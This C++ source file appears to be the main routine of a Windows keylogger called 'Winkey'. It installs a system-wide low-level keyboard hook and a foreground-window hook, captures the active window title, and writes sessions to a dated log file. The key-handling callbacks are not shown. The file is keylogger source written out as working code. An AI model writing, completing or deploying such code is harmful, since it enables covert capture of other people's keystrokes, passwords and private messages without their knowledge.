#include "Winkey.h"
#include <iostream>
#include <iomanip>
#include <sstream>

WinkeyContext *g_winkey = new WinkeyContext();

int main(int argc, char *argv[])
{

    (void)argc;
    (void)argv;

    SYSTEMTIME st;
    GetLocalTime(&st);

    std::ostringstream oss;
    oss << "Z:\\winkey_"
        << st.wYear << "-"
        << std::setw(2) << std::setfill('0') << st.wMonth << "-"
        << std::setw(2) << std::setfill('0') << st.wDay
        << ".log";

    g_winkey->logPath = oss.str();

    LogSession("[SESSION STARTED]");

    char title[256] = {0};
    GetWindowTextA(GetForegroundWindow(), title, sizeof(title));
    g_winkey->currentWindow = title;

    g_winkey->hookKeyboard = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardHook, nullptr, 0);
    g_winkey->hookEvent = SetWinEventHook(EVENT_SYSTEM_FOREGROUND, EVENT_SYSTEM_FOREGROUND,
                                          nullptr, WinEventProc, 0, 0,
                                          WINEVENT_OUTOFCONTEXT | WINEVENT_SKIPOWNPROCESS);

    MSG msg;
    while (GetMessage(&msg, nullptr, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    LogSession("[SESSION ENDED]");
    return 0;
}
